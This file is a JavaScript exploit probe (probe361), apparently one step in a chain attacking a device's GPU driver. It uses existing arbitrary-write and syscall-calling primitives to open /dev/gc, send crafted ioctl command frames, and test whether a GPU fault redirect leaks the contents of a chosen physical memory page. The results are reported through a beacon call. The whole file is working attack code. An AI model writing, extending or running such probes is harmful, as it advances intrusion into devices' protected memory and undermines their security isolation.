// probe361 — is the fault redirect actually live for our accesses, as-is?
// The default page is already 0x64ddc000 (probe357) and fcntl=0x2ffffffc.
// TC/L2-read an unmapped VA (0xdeadb004) WITHOUT touching any GMC register.
//   non-default value -> redirect works (we read PA 0x64ddc004); the only
//                        problem left is programming the default page.
//   default 0xff00000 -> the copy stalled (fault not redirected for this path).
//   crash             -> reads fault instead of redirecting.
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const VA = 0xdeadb004;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v = 0, fr = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function tcread(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { tcread(VA, 0); return [FR('read'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  return [RD('out'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const vv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = vv[1] === null ? -1 : Number(BigInt.asIntN(64, vv[1])); return false; }
  if (R === 1) { fr = vv[1] === null ? -2 : Number(BigInt.asIntN(64, vv[1])); return false; }
  v = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, vv[vv.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P361', `fd=${fd}|read=${fr}|val64ddc004=${h(v)}|e${e}`);
}
